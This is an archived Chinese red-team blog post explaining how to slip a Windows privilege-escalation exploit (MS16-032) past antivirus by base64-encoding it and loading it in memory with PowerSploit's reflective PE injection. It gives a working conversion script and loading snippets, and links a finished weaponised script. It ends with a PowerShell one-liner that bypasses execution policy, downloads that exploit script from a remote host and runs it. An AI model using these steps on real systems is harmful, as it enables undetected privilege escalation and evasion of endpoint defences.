---
title: BypassAV With ReflectivePEInjection
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/BypassAV_With_ReflectivePEInjection.html
published_at: '2017-12-27'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Powershell
- bypassav
summary: 有时候，使用某些exp进行提权的时候，exp可能会被查杀，当然，有源码的话，我们可以在源码上进行修改进行免杀处理，但是今天介绍的是另外一只方法，即使用PEloader来加载exp。powershell的PEloader在这里，查看代码我们可以看到，这个脚本使用非常简单，具体代码如下：12$PEBytes
  = [IO.F...
license: 版权归原作者所有
content_hash: sha256:d7e11cfe5ebaa4c7152774505a8fd10df0b5b4aa11e148b9db499f23fd08dde3
---

> **原文标题**：BypassAV With ReflectivePEInjection
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/BypassAV_With_ReflectivePEInjection.html>
> **发布日期**：2017-12-27 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

有时候，使用某些exp进行提权的时候，exp可能会被查杀，当然，有源码的话，我们可以在源码上进行修改进行免杀处理，但是今天介绍的是另外一只方法，即使用PEloader来加载exp。
powershell的PEloader在[这里](https://github.com/PowerShellMafia/PowerSploit/blob/master/CodeExecution/Invoke-ReflectivePEInjection.ps1)，查看代码我们可以看到，这个脚本使用非常简单，具体代码如下：

```powershell
$PEBytes = [IO.File]::ReadAllBytes('DemoEXE.exe')
Invoke-ReflectivePEInjection -PEBytes $PEBytes -ExeArgs "Arg1 Arg2 Arg3 Arg4"
```

获取exp的字节流，之后再在内存中加载exp，所以思路也很简单，我们只需要把需要的exp转换成字符串，写入脚本，就可以构造一个powershell脚本。

这里整理了一个脚本方便转换：

```powershell
function Convert-BinaryToString {
   [CmdletBinding()] param (
      [string] $FilePath
   )
   try {
      $ByteArray = [System.IO.File]::ReadAllBytes($FilePath);
   }
   catch {
      throw "Failed to read file. Ensure that you have permission to the file, and that the file path is correct.";
   }
   if ($ByteArray) {
      $Base64String = [System.Convert]::ToBase64String($ByteArray);
   }
   else {
      throw '$ByteArray is $null.';
   }
   $Base64String | set-content ("b64.txt")
}
```

使用zcgonvh的16032做演示。使用脚本转换：

```powershell
PS C:\Users\evi1cg\Desktop\16_032> . .\Convert-BinaryToString.ps1
PS C:\Users\evi1cg\Desktop\16_032> Convert-BinaryToString -FilePath .\ms16-032_x64.exe
```

生成base64的字符串并存储在b64.txt中。

![4B544212-75E6-4CAD-839C-18F77CA759EA.png](./images/01.webp)

使用如下命令进行转换：

```powershell
$InputString = "base64string"
$PEBytes = [System.Convert]::FromBase64String($InputString)
```

之后就可以使用

```powershell
Invoke-ReflectivePEInjection -PEBytes $PEBytes
```

进行加载，最后分享一下最终的脚本：

[E2P_MS16-032.ps1](https://raw.githubusercontent.com/Ridter/Pentest/master/powershell/MyShell/E2P_MS16-032.ps1)

使用方式为：

```powershell
E2P_MS16-032 -Command '"net user"'
```

![photo_2017-12-27_20-07-13.jpg](./images/02.webp)

脚本GIT：[Pentest](https://github.com/ridter/pentest)。

远程加载命令：

```powershell
powershell -nop -exec bypass -c "IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/Ridter/Pentest/master/powershell/MyShell/E2P_MS16-032.ps1');E2P_MS16-032 -Command '\"whoami\"'"
```

![717403C9-86AA-4594-A35F-9D0A1307088C.png](./images/03.webp)
